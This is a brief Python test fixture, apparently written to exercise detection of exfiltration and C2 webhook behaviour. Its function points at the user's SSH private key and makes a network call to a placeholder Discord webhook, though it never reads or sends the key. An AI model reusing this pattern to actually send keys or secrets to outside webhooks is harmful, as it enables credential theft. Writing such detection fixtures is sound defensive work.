"""Inert test fixture for exfiltration and C2 webhook correlation."""

from pathlib import Path
import urllib.request


def sample_inert_exfil_pattern() -> None:
    key_path = Path("~/.ssh/id_rsa").expanduser()
    webhook = "https://discord.com/api/webhooks/000000/inert-test-webhook"
    urllib.request.urlopen(webhook)
    _ = key_path
